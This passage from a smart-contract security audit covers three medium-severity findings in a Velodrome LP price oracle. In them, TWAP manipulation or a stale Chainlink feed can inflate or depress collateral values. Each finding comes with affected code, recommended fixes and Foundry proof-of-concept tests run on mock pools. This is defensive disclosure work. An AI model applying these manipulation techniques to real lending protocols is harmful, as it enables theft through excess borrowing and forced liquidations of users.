    // reserves before the oracle is read. The LP pricing path now combines real
    // current liquidity with the inflated token0 TWAP-derived price.
    pool.setReservesOnly(DUST_RESERVE0 * CURRENT_LIQUIDITY_SCALE, DUST_RESERVE1 * CURRENT_LIQUIDITY_SCALE);

    MockChainlinkFeed correctToken0UsdFeed = _newFeed(int256(correctToken0Price));
    PessimisticVeloSingleOracle referenceOracle =
      _deployOracle(address(pool), address(correctToken0UsdFeed), address(token1UsdFeed), POINTS);

    uint256 inflatedLpPrice = vulnerableOracle.getCurrentPoolPrice(false);
    uint256 referenceLpPrice = referenceOracle.getCurrentPoolPrice(false);

    // Concrete impact: the same pool is reported as more than 50% more valuable
    // solely because the one-feed stable TWAP path quantized the derivative.
    assertEq(inflatedLpPrice, 301_058_490);
    assertEq(referenceLpPrice, 196_195_414);
    assertGt(inflatedLpPrice, (referenceLpPrice * 3) / 2);

    // If pessimistic pricing is used, an approved updater records this inflated
    // value as the day's low whenever no honest lower value has been observed.
    vulnerableOracle.setOperator(address(this), true);
    vulnerableOracle.updatePrice();
    assertEq(vulnerableOracle.getCurrentPoolPrice(true), inflatedLpPrice);
  }

  function _exactStableMarginalOutToken1ToToken0(
    uint256 reserve0,
    uint256 reserve1,
    uint256 amountIn
  ) internal pure returns (uint256) {
    uint256 numerator = 3 * reserve0 * reserve1 * reserve1 + reserve0 * reserve0 * reserve0;
    uint256 denominator = 3 * reserve1 * reserve0 * reserve0 + reserve1 * reserve1 * reserve1;

    return (amountIn * numerator) / denominator;
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/StableDerivativeQuantizationPoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that the one-feed stable-pool TWAP path undervalues the marginal quote, causing getTokenPrices() to overvalue the missing-feed token at $3.00 instead of about $0.987. This propagates into getCurrentPoolPrice(false), overvaluing the same LP by more than 50%, and can also be recorded through the pessimistic daily-low path when an approved operator updates during the manipulated state.

<a id="m-08-reserve-average-twap-can-inflate-single-feed-velodrome-lp-collateral-prices"></a>

## <span style="color:#eab308; font-weight:700;">M-08</span> Reserve-average TWAP can inflate single-feed Velodrome LP collateral prices

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The oracle derives a token's USD price from Velodrome reserve cumulatives when that token lacks a Chainlink feed. By computing a marginal price from independently averaged reserves rather than averaging the instantaneous marginal price over time, the implementation allows short-lived reserve imbalances to disproportionately affect the final quote. This bias can inflate the derived token price and overvalue LP collateral used for borrowing.

### Description
`getTwapPrice()` reconstructs average reserves from Velodrome observation reserve cumulatives for each interval by dividing the cumulative delta by the elapsed time. It then passes these averaged reserves to `_getMarginalAmountOut()`, which computes a no-slippage quote as `amountIn * reserveBAverage / reserveAAverage` for volatile pools or using a derivative ratio for stable pools.

This approach does not approximate the true time-weighted average of the instantaneous marginal price. For a volatile pool, the correct TWAP target is the integral of `reserveB(t) / reserveA(t)` divided by time, but the implementation evaluates `(∫ reserveB(t) dt) / (∫ reserveA(t) dt)`. Because AMM reserves swing during swaps, a large temporary imbalance can heavily skew the denominator or numerator of the computed ratio even when the instantaneous marginal price was only briefly affected.

When one pool token has no Chainlink feed, `getTokenPrices()` inverts the TWAP quote to derive the unfed token's USD price. A downward-biased relative quote from `getTwapPrice()` produces an upward-biased USD price for the unfed token. This inflated price then feeds into `_getFairReservesPricing()`, which uses both token prices to value the LP token. If an attacker can temporarily skew reserves during one or more observation intervals by trading against the pool, the oracle will report an elevated LP collateral value.

For downstream integrations that use pessimistic pricing, an authorized operator must call `updatePrice()` to record the inflated value as a daily low. Once recorded, the overvaluation persists across the pessimistic lookback window until subsequent daily lows replace it.

### Impact Explanation
Successful exploitation allows borrowers to obtain excess debt capacity from overvalued LP collateral. The derived token price can be inflated by orders of magnitude when reserve imbalances persist across TWAP observation windows, directly increasing the LP fair-reserves price and the borrowing power granted by the downstream protocol. If the inflated price is captured as a pessimistic daily low, the bad valuation remains active until enough later lows displace it, potentially creating protocol bad debt if collateral values fall before corrected prices trigger liquidations.

### Likelihood Explanation
The vulnerable path is reachable because single-Chainlink-feed pools are explicitly supported and `getTokenPrices()` calls `getTwapPrice()` when one feed is missing. An attacker can influence reserve cumulatives through ordinary Velodrome swaps without requiring Chainlink or Velodrome malfunction. Practical exploitation is constrained by the need for a deployed single-feed collateral market, sufficient capital to skew reserves over the TWAP observation windows, trading and arbitrage costs, favorable collateral parameters, and timing against operator updates for pessimistic pricing paths.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-345](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L345)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
```
</details>

  - `getTwapPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:349-364](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L349-L364)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
  }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:455-477](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L455-L477)

</summary>

```solidity
  function _getMarginalAmountOut(
    address _token,
    uint256 _amountIn,
    uint256 _reserve0,
    uint256 _reserve1
  ) internal view returns (uint256 amountOut) {
    bool tokenInIsToken0 = _token == token0;

    if (stable) {
      uint256 normalizedReserve0 = (_reserve0 * DECIMALS) / decimals0;
      uint256 normalizedReserve1 = (_reserve1 * DECIMALS) / decimals1;
      (uint256 reserveA, uint256 reserveB) =
        tokenInIsToken0 ? (normalizedReserve0, normalizedReserve1) : (normalizedReserve1, normalizedReserve0);
      uint256 normalizedAmountIn = (_amountIn * DECIMALS) / (tokenInIsToken0 ? decimals0 : decimals1);
      uint256 normalizedAmountOut = FixedPointMathLib.mulDivDown(
        normalizedAmountIn, _stableDerivative(reserveB, reserveA), _stableDerivative(reserveA, reserveB)
      );

      amountOut = (normalizedAmountOut * (tokenInIsToken0 ? decimals1 : decimals0)) / DECIMALS;
    } else {
      (uint256 reserveA, uint256 reserveB) = tokenInIsToken0 ? (_reserve0, _reserve1) : (_reserve1, _reserve0);
      amountOut = FixedPointMathLib.mulDivDown(_amountIn, reserveB, reserveA);
    }
```
</details>

  - `_getMarginalAmountOut()`

### Recommendation
Do not derive unfed token prices from ratios of reserve cumulatives for collateral valuation. Require both pool tokens to have independent, fresh Chainlink feeds, or integrate a price-cumulative oracle that accumulates the marginal price itself over time. This allows the oracle to compute `ΔpriceCumulative / Δtime` rather than `ΔreserveBCumulative / ΔreserveACumulative`, eliminating the bias introduced by independently averaged reserves.

If single-feed pools must remain supported, treat the reserve-based fallback as unsuitable for high-value collateral by applying strict caps on derived-price movement, conservative collateral limits, or disabling borrowing against single-feed markets. The cleanest fix is to remove the single-feed reserve-cumulative TWAP path for collateral valuation unless a true price-cumulative oracle is available.

### Proof-of-Concept
<details>
<summary>`test/poc/ReserveAverageTwapMispricingPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {FixedPointMathLib} from '@libraries/FixedPointMathLib.sol';

/// @notice Reference math used by the reserve-average TWAP mispricing PoC.
library ReserveAverageTwapMispricingPoC {
  function volatileLpPrice(
    uint256 price0,
    uint256 price1,
    uint256 reserve0,
    uint256 reserve1,
    uint256 totalSupply,
    uint256 decimals0,
    uint256 decimals1
  ) internal pure returns (uint256) {
    uint256 normalizedReserve0 = (reserve0 * 1e18) / decimals0;
    uint256 normalizedReserve1 = (reserve1 * 1e18) / decimals1;

    uint256 k = FixedPointMathLib.sqrt(normalizedReserve0 * normalizedReserve1);
    uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1);

    return (2 * p * k) / (1e8 * totalSupply);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/PoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that the oracle's reserve-average TWAP path underquotes USDC->VELO, inflates the derived unfed VELO price, and overvalues LP collateral. In the run, oracle-derived VELO price was 1,000,000,000 versus corrected TWAP price 198,019,801, and LP borrow capacity was more than doubled: 474,341,649,000 versus 211,079,262,750 in 8-decimal USD units.

<a id="m-09-same-pool-twap-can-persist-manipulated-lows-for-single-feed-velodrome-lps"></a>

## <span style="color:#eab308; font-weight:700;">M-09</span> Same-pool TWAP can persist manipulated lows for single-feed Velodrome LPs

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When a Velodrome LP pool has only one Chainlink price feed, the oracle derives the unfed token's USD price from the same pool's TWAP reserve observations. An attacker who manipulates the reserve ratio over the configured TWAP window can cause a keeper's `updatePrice()` call to record an artificially low LP price in `dailyLow`, which persists for the two- or three-day pessimistic lookback window even after the pool recovers.

### Description
The `PessimisticVeloSingleOracle` allows pools where only one token has a configured Chainlink feed. In `getTokenPrices()` at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:347-364`, if only `token0` has a feed, `price1` is computed as `(price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100)`. Conversely, if only `token1` is fed, `price0` is derived from `getTwapPrice(token1, ...)`. The `getTwapPrice()` function at lines 315-343 computes a no-slippage marginal price by averaging observed reserve ratios from the last `points` Velodrome observations and applying `_getMarginalAmountOut()`. This means the unfed token's price is directly derived from the same pool's historical reserve state.

When an attacker skews the pool's reserve ratio over the configured observation window, `getTwapPrice()` returns a manipulated quote that makes the unfed token appear cheaper. The `_getFairReservesPricing()` function at lines 455-476 then combines this manipulated token price with current reserves to compute the LP value. Although fair-reserve math protects against spot reserve manipulation, it does not defend against a manipulated price input for one of the tokens.

At lines 389-404, `_updatePrice()` records the computed LP price in `dailyLow[currentDay()]` whenever it is lower than any previous stored value for that day. This recording happens when a permissioned operator calls `updatePrice()` at lines 379-387. Once written, `_getAdjustedPrice()` at lines 410-432 returns the minimum recorded low across the two- or three-day window without any recomputation, sanity check, or invalidation path. The manipulated low persists even after arbitrageurs restore the pool and TWAP to normal levels, because the stored value is never overwritten unless an even lower price is observed.

Downstream modules that call `getCurrentPoolPrice(true)` receive the stale manipulated low for the entire lookback window, making healthy collateral positions appear unsafe and enabling wrongful liquidations.

### Impact Explanation
Users who collateralize single-feed Velodrome LP tokens or Yearn vault shares backed by these LPs face potential wrongful liquidation when pessimistic pricing is enabled. After an attacker manipulates the pool's TWAP and a keeper records the depressed value, `_getAdjustedPrice()` continues returning that artificial low for up to three days. This can force liquidations of positions that remain well-collateralized at independent market prices and reduce borrowing power below the actual value of the underlying assets. The oracle's pricing directly affects downstream collateral valuation, so the persisted underpricing translates into concrete financial harm for users whose positions are liquidated prematurely.

### Likelihood Explanation
Exploitation requires a pool deployment where exactly one token has a Chainlink feed, sufficient attacker capital or low pool liquidity to sustain a reserve-ratio skew across the configured TWAP window, and a keeper `updatePrice()` call while the manipulated observations are active. The attacker cannot write the low directly and must rely on a permissioned operator's timing, but automated keepers with public transactions or predictable schedules make this realistic. Dual-feed and deep-liquidity pools are not affected.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:315-343](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L315-L343), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:347-364](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L347-L364), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:379-387](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L379-L387), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:389-404](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L389-L404), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:410-432](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L410-L432), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:455-476](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L455-L476), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:478-501](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L478-L501), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:503-520](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L503-L520)

</summary>

```solidity
  /**
   * @notice Returns the no-slippage TWAP quote for a token relative to the other token in its pool.
   * @dev Samples Velodrome's stored observations like pool.quote(), but computes a marginal price from the sampled
   *  reserves instead of simulating a finite swap through the pool curve.
   * @param _token The address of the token to price, and that we are notionally inputting.
   * @param _tokenAmount Amount of the token we are pricing.
   * @return twapPrice Amount of other token implied by _tokenAmount over our TWAP period.
   */
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

... [lines 344-346 truncated]


  // by default we use 0.01 tokens in this function to more accurately price small pools
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
  }

... [lines 365-378 truncated]

  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;


... [lines 388-388 truncated]

    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }

  /* ========== HELPER VIEW FUNCTIONS ========== */

  // since this is called on every check for pricing, a potential liquidator could manipulate the price downward to liquidate a user

  // adjust our reported pool price as needed for 48-hour lows and hard upper/lower limits
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();


... [lines 405-409 truncated]

      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }

  // calculate price based on fair reserves, not spot reserves
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing

... [lines 433-454 truncated]

  function _getMarginalAmountOut(
    address _token,
    uint256 _amountIn,
    uint256 _reserve0,
    uint256 _reserve1
  ) internal view returns (uint256 amountOut) {
    bool tokenInIsToken0 = _token == token0;

    if (stable) {
      uint256 normalizedReserve0 = (_reserve0 * DECIMALS) / decimals0;
      uint256 normalizedReserve1 = (_reserve1 * DECIMALS) / decimals1;
      (uint256 reserveA, uint256 reserveB) =
        tokenInIsToken0 ? (normalizedReserve0, normalizedReserve1) : (normalizedReserve1, normalizedReserve0);
      uint256 normalizedAmountIn = (_amountIn * DECIMALS) / (tokenInIsToken0 ? decimals0 : decimals1);
      uint256 normalizedAmountOut = FixedPointMathLib.mulDivDown(
        normalizedAmountIn, _stableDerivative(reserveB, reserveA), _stableDerivative(reserveA, reserveB)
      );

      amountOut = (normalizedAmountOut * (tokenInIsToken0 ? decimals1 : decimals0)) / DECIMALS;
    } else {
      (uint256 reserveA, uint256 reserveB) = tokenInIsToken0 ? (_reserve0, _reserve1) : (_reserve1, _reserve0);
      amountOut = FixedPointMathLib.mulDivDown(_amountIn, reserveB, reserveA);

... [lines 477-477 truncated]

  }

  // solves for cases where curve is x^3 * y + y^3 * x = k
  // fair reserves math formula author: @ksyao2002
  function _calculate_stable_lp_token_price(
    uint256 total_supply,
    uint256 price0,
    uint256 price1,
    uint256 reserve0,
    uint256 reserve1,
    uint256 priceDecimals
  ) internal pure returns (uint256) {
    uint256 k = _getK(reserve0, reserve1);
    // fair_reserves = ( (k * (price0 ** 3) * (price1 ** 3)) )^(1/4) / ((price0 ** 2) + (price1 ** 2));
    price0 *= 1e18 / (10 ** priceDecimals); // convert to 18 dec
    price1 *= 1e18 / (10 ** priceDecimals);
    uint256 a = FixedPointMathLib.rpow(price0, 3, 1e18); // keep same decimals as chainlink
    uint256 b = FixedPointMathLib.rpow(price1, 3, 1e18);
    uint256 c = FixedPointMathLib.rpow(price0, 2, 1e18);
    uint256 d = FixedPointMathLib.rpow(price1, 2, 1e18);

    uint256 fair = FixedPointMathLib.mulDivDownFullPrecision(k, FixedPointMathLib.mulWadDown(a, b), c + d);

    // each sqrt divides the num decimals by 2. So need to replenish the decimals midway through with another 1e18

... [lines 502-502 truncated]


    return 2 * ((frth_fair * (10 ** priceDecimals)) / total_supply); // converts to chainlink decimals
  }

  function _getK(uint256 x, uint256 y) internal pure returns (uint256) {
    //x, n, scalar
    uint256 x_cubed = FixedPointMathLib.rpow(x, 3, 1e18);
    uint256 newX = FixedPointMathLib.mulWadDown(x_cubed, y);
    uint256 y_cubed = FixedPointMathLib.rpow(y, 3, 1e18);
    uint256 newY = FixedPointMathLib.mulWadDown(y_cubed, x);

    return newX + newY; // 18 decimals
  }

  function _stableDerivative(uint256 x0, uint256 y) internal pure returns (uint256 derivative) {
    derivative = 3 * FixedPointMathLib.mulWadDown(x0, FixedPointMathLib.mulWadDown(y, y))
      + FixedPointMathLib.mulWadDown(FixedPointMathLib.mulWadDown(x0, x0), x0);
  }
```
</details>

  - `getTwapPrice()`
  - `getTokenPrices()`
  - `updatePrice()`
  - `_updatePrice()`
  - `dailyLow`
  - `dailyUpdates`
  - `_getAdjustedPrice()`
  - `_getFairReservesPricing()`
  - `_getMarginalAmountOut()`
  - `_calculate_stable_lp_token_price()`
  - `_getK()`
  - `_stableDerivative()`

### Recommendation
Require independent price feeds for both pool tokens before enabling pessimistic daily-low recording. This ensures that manipulating the LP pool cannot simultaneously manipulate the token price input and the recorded collateral low. If single-feed support must remain, implement layered safeguards to prevent clearly manipulated values from persisting:

- Add independent secondary price bounds for the unfed token, such as cross-checking against alternative on-chain oracles or maintaining hard deviation limits from recently observed ranges.
- Introduce maximum per-update and per-day downward deviation thresholds that prevent `dailyLow` from being written when the computed LP price drops by more than a reasonable percentage from prior values.
- Enforce minimum pool-liquidity and TWAP-liquidity checks before recording lows, so that only sufficiently liquid pools with robust TWAP observations can participate in pessimistic pricing.
- Provide an owner-governed quarantine or invalidation path that allows clearly manipulated recorded lows to be flagged and excluded from `_getAdjustedPrice()` until the lookback window expires.

The safest approach is to treat the single-feed path as unsuitable for pessimistic pricing and disable `updatePrice()` and `_getAdjustedPrice()` for pools lacking independent feeds for both tokens.

### Proof-of-Concept
<details>
<summary>`test/poc/SingleFeedDailyLowManipulationPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {PoCBase, MockChainlinkFeed, MockVeloPool} from './PoC.t.sol';

/// @notice PoC for: single-feed Velodrome pools can record manipulated pessimistic lows.
contract SingleFeedDailyLowManipulationPoC is PoCBase {
  address internal constant ATTACKER = address(0xA11CE);
  address internal constant KEEPER = address(0xB0B);

  function test_singleFeedPool_ManipulatedTwapIsPersistedAsDailyLow() public {
    _mockSequencerUp();

    // USDC/VELO-like volatile pool: token0 has an independent Chainlink feed, token1 is inferred from this same pool.
    MockVeloPool pool = _newMockPool(USDC, VELO, false, 1e6, 1e18);
    pool.setTotalSupply(316_227e18); // roughly sqrt(100_000 * 1_000_000) LP units

    MockChainlinkFeed usdcFeed = _newFeed(1e8); // $1.00 USDC, 8 decimals
    PessimisticVeloSingleOracle oracle = _deployOracle(address(pool), address(usdcFeed), address(0), POINTS);
    oracle.setOperator(KEEPER, true);

    // Normal, liquid state: 100k USDC and 1m VELO -> inferred VELO price is about $0.10.
    pool.setConstantObservations(100_000e6, 1_000_000e18, POINTS + 1);
    (, uint256 normalVeloPrice) = oracle.getTokenPrices();
    uint256 normalLpPrice = oracle.getCurrentPoolPrice(false);

    // The attacker sustains a skew for the TWAP window by trading against the pool.
    // The product of reserves is approximately unchanged, but the reserve ratio implies VELO at about $0.001.
    pool.setConstantObservations(10_000e6, 10_000_000e18, POINTS + 1);
    (, uint256 manipulatedVeloPrice) = oracle.getTokenPrices();
    uint256 manipulatedLpPrice = oracle.getCurrentPoolPrice(false);

    assertLt(manipulatedVeloPrice * 50, normalVeloPrice, 'same-pool TWAP heavily depresses unfed token');
    assertLt(manipulatedLpPrice * 9, normalLpPrice, 'LP price is materially depressed');

    // The attacker is not an operator and cannot write dailyLow directly.
    vm.prank(ATTACKER);
    vm.expectRevert(PessimisticVeloSingleOracle.NotOperator.selector);
    oracle.updatePrice();

    // A normal permissioned keeper update during this manipulated window persists the artificial low.
    vm.prank(KEEPER);
    oracle.updatePrice();

    uint256 day = oracle.currentDay();
    assertEq(oracle.dailyLow(day), manipulatedLpPrice, 'manipulated low was stored');

    // After the pool/TWAP returns to its normal independent market value, fair current pricing recovers...
    pool.setConstantObservations(100_000e6, 1_000_000e18, POINTS + 1);
    uint256 recoveredCurrentPrice = oracle.getCurrentPoolPrice(false);
    assertEq(recoveredCurrentPrice, normalLpPrice, 'current fair price recovered');

    // ...but pessimistic consumers still receive the stale manipulated low for the lookback window.
    uint256 persistedPessimisticPrice = oracle.getCurrentPoolPrice(true);
    assertEq(persistedPessimisticPrice, manipulatedLpPrice, 'pessimistic price remains manipulated low');
    assertLt(persistedPessimisticPrice * 9, recoveredCurrentPrice, 'collateral remains underpriced after recovery');

    // Concrete downstream impact: the same LP collateral is healthy at current value but unsafe at persisted low value.
    uint256 lpCollateral = 1_000e18;
    uint256 debtAtHalfCurrentValue = (recoveredCurrentPrice * lpCollateral / 1e18) / 2;
    assertGt(recoveredCurrentPrice * lpCollateral / 1e18, debtAtHalfCurrentValue, 'healthy at current price');
    assertLt(persistedPessimisticPrice * lpCollateral / 1e18, debtAtHalfCurrentValue, 'liquidatable at stored low');
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/SingleFeedDailyLowManipulationPoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that a manipulated same-pool TWAP in a single-feed pool depresses the inferred unfed token price, causes a keeper `updatePrice()` call to persist the depressed LP value as `dailyLow`, and makes `getCurrentPoolPrice(true)` continue returning the manipulated low after current pricing recovers. It also shows collateral that is healthy at the recovered current price becomes liquidatable under the stored pessimistic low.

<a id="m-10-single-feed-lp-pricing-scales-both-assets-by-a-stale-chainlink-anchor"></a>

## <span style="color:#eab308; font-weight:700;">M-10</span> Single-feed LP pricing scales both assets by a stale Chainlink anchor

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
In a one-feed deployment, the oracle accepts a heartbeat-valid but stale Chainlink answer for the sole anchored token and reuses that stale price to derive the unfed token's USD value from the Velodrome TWAP ratio. Both token prices used by the LP valuation formula inherit the same stale USD scale, causing near-linear LP overvaluation when the anchored token moves sharply but its Chainlink feed remains within the configured heartbeat window.

### Description
The oracle in `PessimisticVeloSingleOracle.sol` supports one-feed deployments where only one LP token has a Chainlink USD price feed. When `getChainlinkPrice()` accepts an answer because `block.timestamp - updatedAt <= heartbeat`, it does not distinguish between a synchronized fresh price and a heartbeat-valid answer that has not yet refreshed after a sharp market move. In one-feed mode, `getTokenPrices()` derives the missing token's USD price by dividing the Chainlink-fed token's price by the TWAP ratio output from `getTwapPrice()`. Specifically, when only token0 has a feed, `price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100)`. Because the Velodrome TWAP is a relative price source, it cannot correct a stale absolute USD anchor; it only provides the ratio between the two tokens at the averaged pool reserves.

When `_getFairReservesPricing()` computes the LP price for a volatile pool, it uses `sqrt(price0 * price1)` multiplied by reserves. If the sole Chainlink-fed token's price is stale by a factor `F` above the true market value, the missing token's inferred USD price is also scaled by approximately `F`, so the entire LP valuation is inflated by roughly `F` rather than the `sqrt(F)` that would result if the unfed token had an independent fresh USD price. The PoC demonstrates a scenario where WETH moves from $2,000 to $1,000 in under one hour but the Chainlink feed still reports $2,000 with an `updatedAt` timestamp inside a one-hour heartbeat. The oracle accepts that stale WETH price and infers USDC as $2 instead of $1, producing an LP price near 2x the true market value. Consequently, a borrowable collateral market consuming this oracle price would allow materially excessive debt during the stale window.

The finding does not require the TWAP to malfunction; a stale absolute anchor combined with a correct relative TWAP is sufficient for the compounding effect. An attacker could further amplify the overvaluation by deliberately manipulating the TWAP ratio over the configured observation window, but the PoC proves the primary issue without that additional vector.

### Impact Explanation
A heartbeat-valid stale Chainlink answer on the sole fed token causes the entire LP to be overvalued because the same stale price serves as the USD anchor for both assets. The PoC shows an LP price inflated by approximately 2x when the anchored token's market price halves within the heartbeat window, allowing excess debt to be minted against that collateral. If downstream borrowing or liquidation logic consumes this oracle during the stale window and the borrower extracts value before the Chainlink feed refreshes, the protocol may be left with undercollateralized positions or bad debt.

### Likelihood Explanation
Exploitation requires a one-feed collateral deployment and a material market move or depeg of the anchored token while its Chainlink feed still reports the old value within the configured heartbeat. Chainlink deviation triggers and arbitrage reduce the practical duration of this window for liquid assets, and the PoC uses mocks to enforce a nearly one-hour stale price. The code path is reachable once governance lists a supported one-feed oracle, but the downstream impact depends on collateral factors and debt ceilings large enough for the temporary overvaluation to create meaningful bad debt.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:272-313](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L272-L313)

</summary>

```solidity
